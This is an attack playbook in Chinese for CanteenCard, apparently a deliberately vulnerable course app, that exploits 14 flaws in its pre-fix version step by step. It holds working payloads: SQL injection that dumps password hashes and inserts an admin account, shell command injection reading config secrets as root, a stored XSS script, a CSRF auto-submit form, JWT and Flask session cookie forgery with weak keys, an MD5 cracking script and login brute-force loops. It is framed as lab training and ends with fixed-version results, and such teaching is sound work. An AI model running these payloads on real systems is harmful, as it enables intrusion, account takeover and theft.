# CanteenCard 攻击操作手册

> 站在攻击者的角度，逐个利用 CanteenCard **修复前**版本里的 14 个漏洞。
> 每条命令都在真实环境里跑通过，输出是实测结果。
>
> ⚠️ **仅用于本课程的练习靶场。** CanteenCard 是 EPITA 计算机安全课的故意留洞应用，
> README 明确写着“不要部署到任何真实环境”。只在你自己搭的、你有权测试的实例上运行这些命令。

---

## 0. 准备靶场（修复前的脆弱版本）

当前 `main`（提交 `3b4f693`）的漏洞**已经全部修复**，直接打是打不动的。要复现攻击，先把审计开始前的基线 `9b7841b` 单独跑起来。

用一个独立的 git worktree 和独立端口启动，不影响你 `main` 上正在跑的那套：

```bash
git worktree add -d /tmp/cc-vuln 9b7841b
```

```bash
cd /tmp/cc-vuln && sed -i '' -e 's/"5433:5432"/"5499:5432"/' -e 's/"8081:5000"/"8099:5000"/' docker-compose.yml && docker compose -p canteenvuln up -d --build
```

> Linux 上把 `sed -i ''` 换成 `sed -i`。
> 靶场地址变成 **http://localhost:8099**。下文所有命令都用这个地址。

打完之后清理（见文末第 15 节）。

**靶场里的账号**（密码在第 11 节会被我们破出来）：

| 角色 | 用户名 | 初始余额 |
|---|---|---|
| 学生 | `alice`（我们唯一拿到的账号）/ bob / carol … | 20.00 € |
| 收银员 | `cashier.wu`（id 2）/ `cashier.diaz` | — |
| 管理员 | `admin`（id 1） | — |

我们的**起点**：只有一个学生账号 `alice / alicepw`。目标是一路打到容器内的 root。

先登录拿到会话 cookie，后面很多攻击都要用：

```bash
curl -s -c alice.jar -d username=alice -d password=alicepw http://localhost:8099/login
```

---

## 攻击总览

| # | 漏洞 | 需要什么身份 | 打到的效果 | 严重度 |
|---|---|---|---|---|
| 1 | SQL 注入 | 任一学生 | 读全部密码哈希 / 改余额 / 插管理员 | 严重 |
| 2 | 命令注入 | 管理员（可由 #1 或 #10 获得） | 容器内 root 执行任意命令 | 高 |
| 3 | 存储型 XSS | 任一学生 | 在他人浏览器里执行 JS，偷 API token | 高 |
| 4 | 缺少角色检查 | 任一学生 | 给任意卡充任意金额 | 严重 |
| 5 | IDOR 越权 | 任一登录用户 | 读所有人的收据 | 高 |
| 6 | CSRF | 诱导一名已登录学生点链接 | 以其身份转账 | 高 |
| 7 | 登录不限次 | 无 | 无限撞库 | 中 |
| 8 | 密钥进了 Git 历史 | 能读仓库的人 | 直接拿到管理员密码 | 严重 |
| 9 | JWT 密钥弱 | 无 | 伪造收银员 token，随意充值 | 严重 |
| 10 | Session 密钥弱 | 无 | 伪造 admin cookie，直进后台 | 严重 |
| 11 | MD5 存密码 | 有哈希（由 #1 得到） | 秒破全部学生密码 | 高 |
| 12 | 容器权限过大 | 任一代码执行（由 #2 得到） | root + 数据库密码 + 全部源码 | 中 |
| 13 | 转账无金额规则 | 任一学生 | 偷别人的钱 / 透支 / 搞坏余额 | 严重 |
| 14 | Debug 模式开着 | 无 | 读报错附近的源码 | 低 |

**完整攻击链（只靠一个学生账号）：**
`alice 登录` → **#1 SQLi** 插入管理员 `evil` → 用 `evil` 登录 → **#2 命令注入** → **#12** 容器内 root + 数据库密码。

---

## 1. SQL 注入 —— `/search`

`q` 参数被直接拼进 SQL 字符串，闭合引号后就能注入任意语句。

**读出所有人的用户名、角色、密码哈希：**

```bash
curl -s -b alice.jar --get \
  --data-urlencode "q=zzz' UNION SELECT id, username||':'||role||':'||password FROM users --" \
  http://localhost:8099/search
```

实测返回里能看到全部 15 个账号，例如：

```
carol:student:76725732e76a941ff7f1a2f38c067e9a
admin:admin:6ada084e96f5b497ba8b397fd641e9f5
cashier.wu:cashier:c378985d629e99a4e86213db0cd5e70d
```

> `zzz` 保证正常结果为空，`UNION` 把 users 表拼进来，两列正好对上 `SELECT id, username`，`--` 注释掉后面的 `ILIKE` 尾巴。拿到哈希后接第 11 节破解。

**写数据 —— 直接插一个管理员账号：**

```bash
curl -s -b alice.jar --get \
  --data-urlencode "q=x'; INSERT INTO users (username, password, role) VALUES ('evil', md5('evilpw'), 'admin') --" \
  http://localhost:8099/search
```

然后用它登录，你就是管理员了：

```bash
curl -s -c evil.jar -d username=evil -d password=evilpw http://localhost:8099/login
```

这一步把你从“学生”提权成“管理员”，直接解锁第 2 节的命令注入。

---

## 2. 命令注入 —— `/admin/export-info`

文件名被拼进 shell 命令（`"ls -l " + EXPORT_DIR + name`，且 `shell=True`）。需要管理员身份——用第 1 节插入的 `evil`（或第 10 节伪造的 cookie）。

```bash
curl -s -b evil.jar \
  --data-urlencode "name=x; id; cat /app/config.env" \
  http://localhost:8099/admin/export-info
```

实测输出里有：

```
uid=0(root) gid=0(root) groups=0(root)
DB_PASSWORD=canteen_pg_pw_2025
```

> 分号让 `id` 和 `cat` 作为独立命令执行。因为容器以 root 运行（第 12 节），拿到的是 **root 权限**和**数据库密码**。到这一步，一个普通学生账号已经完成了对整台 web 容器的完全控制。

---

## 3. 存储型 XSS —— 转账留言

钱包页的留言列用了 `{{ t.message|safe }}`，不转义。往留言里塞脚本，付款人和收款人打开钱包页时都会执行。

**投放载荷**（偷 API token，弹窗演示）：

```bash
curl -s -b alice.jar \
  --data-urlencode "to=bob" \
  --data-urlencode "amount=0.01" \
  --data-urlencode 'message=<script>alert(document.querySelector(".token").textContent)</script>' \
  http://localhost:8099/transfer
```

**确认脚本被原样写进了页面**（没有被转义）：

```bash
curl -s -b alice.jar http://localhost:8099/wallet | grep '<script>alert'
```

实测能原样 grep 到 `<script>alert(document.querySelector(".token")…</script>`，说明脚本会在浏览器里执行。真实攻击里会把 token 外带到攻击者的服务器，从而冒用受害者的 API 身份读收据等。

> 用浏览器登录 `bob` 打开 `/wallet`，就能亲眼看到弹窗。修复后同一段文字会显示成纯文本 `&lt;script&gt;`。

---

## 4. 缺少角色检查 —— `/topup`

`/topup` 只检查“已登录”，没检查收银员角色。学生可以给自己充钱。

```bash
curl -s -b alice.jar -d username=alice -d amount=100.00 http://localhost:8099/topup
curl -s -b alice.jar http://localhost:8099/wallet | grep balance
```

实测 alice 余额从 20.00 变成 **120.00**。金额随便填。

---

## 5. IDOR 越权读取 —— `/api/receipt/<id>`

只按 id 查收据，不验证调用者是不是当事人。遍历 id 就能读所有人的交易。

```bash
curl -s -b alice.jar http://localhost:8099/api/receipt/1
```

实测返回收据 #1（`bob → carol`，4.50 €，留言 "Thanks for lunch!"）——跟 alice 毫无关系。

**把所有收据拖下来：**

```bash
for id in $(seq 1 30); do curl -s -b alice.jar http://localhost:8099/api/receipt/$id; done
```

> 用 Bearer token 也行：`-H "Authorization: Bearer <你的token>"`，token 在钱包页底部。

---

## 6. CSRF —— 所有 POST 表单

服务器只认 session cookie，没有 CSRF token。把下面的 HTML 放到任意网站（或本地另起一个端口），诱导一名**已登录**的学生打开，页面一加载就会用他的身份转账给 `mallory`：

```html
<!-- 存成 evil.html，用 python3 -m http.server 9000 之类的起在另一个源上 -->
<form id="f" method="post" action="http://localhost:8099/transfer">
  <input name="to" value="mallory">
  <input name="amount" value="5.00">
  <input name="message" value="gotcha">
</form>
<script>document.getElementById('f').submit()</script>
```

受害者的浏览器会自动带上他对 `localhost:8099` 的 cookie，转账成功，他本人毫不知情。管理员打开类似页面则可被用来删用户、建用户。

> 命令行无法真实复现“浏览器自动带 cookie 的跨站请求”，这个漏洞要用两个浏览器标签页演示。修复后，表单缺少随机 `csrf_token` 会被服务器以 400 拒绝。

---

## 7. 登录不限次 —— `/login`

没有任何次数限制，可以无限撞库。

```bash
for i in $(seq 25); do
  curl -s -o /dev/null -w "%{http_code} " -d username=alice -d password=wrong$i http://localhost:8099/login
done; echo
```

实测 25 次全部返回 `200`，之后正确密码照样能登录（`302`）。配合第 11 节“密码很弱”，撞库几乎必定成功。

**真实撞库**（学生密码就是 `用户名+pw` 这类，见第 11 节）：

```bash
for pw in alicepw alice123 password 123456; do
  curl -s -o /dev/null -w "$pw -> %{http_code}\n" -d username=alice -d password=$pw http://localhost:8099/login
done
```

---

## 8. 密钥进了 Git 历史 —— `.env`

管理员密码曾被提交进 `.env`（提交 `4b89c81`），后来虽然删了文件，但历史里永远还在。**不需要靶场，在仓库里直接读：**

```bash
git show 4b89c81:.env
```

实测输出里有 `POSTGRES_PASSWORD=…` 和 `ADMIN_PASSWORD=…` 的明文。拿着 `ADMIN_PASSWORD` 直接登录 `admin`，无需任何前置漏洞。

```bash
# 把 <从上面读到的密码> 换成真实值
curl -s -c admin.jar -d username=admin -d "password=<从上面读到的密码>" http://localhost:8099/login
```

> 任何能 clone 这个公开仓库的人都能做到。这也是为什么修复的办法是**作废并更换**密码，而不是删文件。

---

## 9. JWT 密钥弱 —— 伪造收银员 token

`JWT_SECRET` 默认退回 `supersecret`，而 compose 根本没设它。任何人（**无需账号**）都能签一个“收银员”token，调用 `/api/topup` 充值。

```bash
TOK=$(python3 - <<'PY'
import base64, hmac, hashlib, json
b = lambda x: base64.urlsafe_b64encode(x).rstrip(b'=').decode()
h = b(json.dumps({"alg": "HS256", "typ": "JWT"}).encode())
p = b(json.dumps({"user_id": 2, "username": "cashier.wu", "role": "cashier"}).encode())
print(h + '.' + p + '.' + b(hmac.new(b'supersecret', (h + '.' + p).encode(), hashlib.sha256).digest()))
PY
)
curl -s -H "Authorization: Bearer $TOK" -H "Content-Type: application/json" \
  -d '{"username":"bob","amount":"500"}' http://localhost:8099/api/topup
```

实测返回 `{"ok": true, "card": "bob", "added": "500.00"}`——凭空给任意卡充了 500 €，全程没有任何账号。

---

## 10. Session 密钥弱 —— 伪造 admin cookie

Flask 的 session 是**签名**的 cookie，密钥 `dev-session-key` 写死在 compose 和代码里。知道密钥就能伪造任意身份，**无需密码直进后台**。

主机上一般没装 Flask，直接借靶场容器里的 Flask 来签：

```bash
COOK=$(docker compose -p canteenvuln -f /tmp/cc-vuln/docker-compose.yml exec -T web \
  python -c "from flask import Flask; from flask.sessions import SecureCookieSessionInterface as S; a=Flask('x'); a.secret_key='dev-session-key'; print(S().get_signing_serializer(a).dumps({'user_id':1,'username':'admin','role':'admin'}))")

curl -s -o /dev/null -w "%{http_code}\n" --cookie "session=$COOK" http://localhost:8099/admin
```

实测返回 `200`，页面是完整的管理后台（用户列表 + Server tools）。有了这个 admin cookie，就能直接接第 2 节的命令注入，连 SQLi 都省了。

> 本机装了 Flask 的话，也可以直接在本机跑那段 Python，不必进容器。

---

## 11. MD5 存密码 —— 秒破全部密码

密码是**不加盐的 MD5**。拿到第 1 节的哈希后，用“用户名 + 常见后缀”的小字典离线碰撞，瞬间破解。

```bash
python3 - <<'PY'
import hashlib
# 把这里换成第 1 节 UNION 注入读到的 <用户名>:<role>:<哈希>
hashes = {
    "alice": "15da1f78ad7d474862865bab1aab4d51",
    "bob":   "f64ec58f956f20eb2b94f83a93d89993",
}
suffixes = ["pw", "123", "123456", "", "2025", "!"]
for user, h in hashes.items():
    for s in [user + suf for suf in suffixes] + ["password", "letmein"]:
        if hashlib.md5(s.encode()).hexdigest() == h:
            print(f"{user} : {s}")
            break
PY
```

实测 `alice:alicepw`、`bob:bobpw` 立刻命中。MD5 一个哈希不到 1 微秒，全部 12 个学生密码加起来 1 毫秒内全破。破出的真实密码可直接登录（比伪造 cookie 更隐蔽，且对已登录接口完全合法）。

---

## 12. 容器权限过大

需要一次代码执行（由第 2 节命令注入拿到），或直接在你自己的靶场上观察。

```bash
# 以 root 运行
docker compose -p canteenvuln -f /tmp/cc-vuln/docker-compose.yml exec -T web id
# 任何用户都能写日志、改备份、读数据库密码
docker compose -p canteenvuln -f /tmp/cc-vuln/docker-compose.yml exec -T web \
  sh -c 'ls -ld /app/backups; cat /app/config.env'
```

实测：`uid=0(root)`，`/app/backups` 权限是 `drwxrwxrwx`（0777），`config.env` 里是数据库密码明文。也就是说第 2 节的命令注入一旦得手，拿到的直接是 root，而不是受限用户——破坏面被放到最大。

---

## 13. 转账无金额规则 —— `/transfer`

`parse_amount` 只判断能不能转成 `Decimal`，不拦**负数、超额、NaN**。扣款/入账/写收据还是三条独立 SQL，没有事务。

**负数 = 反向扣钱（从对方账上偷）：**

```bash
curl -s -b alice.jar -d to=bob -d amount=-10.00 -d message=x http://localhost:8099/transfer
curl -s -b alice.jar http://localhost:8099/wallet | grep balance
```

实测 alice 余额**上升** 10（`balance 130.00`），等于从 bob 账上扣了 10。

**超额 = 透支成负余额：**

```bash
curl -s -b alice.jar -d to=carol -d amount=9999.00 -d message=x http://localhost:8099/transfer
curl -s -b alice.jar http://localhost:8099/wallet | grep balance
```

实测 alice 变成 `-9869.00`。

**NaN = 把双方余额搞坏：**

```bash
curl -s -b alice.jar -d to=dave -d amount=NaN -d message=x http://localhost:8099/transfer
```

> `Decimal("NaN")` 合法，于是双方余额都被更新成 `NaN`，账户直接报废。

---

## 14. Debug 模式开着 —— 泄露源码

`app.run(debug=True)`，任何报错都会吐出 Werkzeug 调试页（含堆栈和源码）。**无需登录**：往登录表单塞一个 NUL 字节即可触发。

```bash
curl -s --data "username=a%00&password=x" http://localhost:8099/login | grep -iE 'Traceback|app\.py'
```

实测返回的是完整的 Werkzeug Debugger 页面，里面有 `Traceback`、`app.py` 的源码行。攻击者能借此摸清代码结构，为其他攻击铺路。

---

## 15. 收尾：拆掉靶场

```bash
cd /tmp/cc-vuln && docker compose -p canteenvuln down -v
```

```bash
cd /Users/alanyu2077/CanteenCard && git worktree remove --force /tmp/cc-vuln
```

> `down -v` 会连同数据库卷一起删掉（我们在攻击里改了一堆余额、插了 `evil` 账号）。

---

## 对照：这些攻击在修复后的版本上会怎样

在当前 `main`（`3b4f693`）上重放：#1 被参数化查询挡掉；#2 不过 shell 且路径受限；#3 显示成纯文本；#4 要收银员；#5 返回 404；#6 缺 token 被 400 拒绝；#7 超过 5 次返回 429；#8 密码已作废；#9/#10 密钥随机生成，伪造失败；#11 改 scrypt，离线碰撞不可行；#12 以普通用户运行；#13 负数/超额/NaN 全被拒；#14 debug 关闭。逐条对照见 [`fixes-before-after.html`](fixes-before-after.html)。
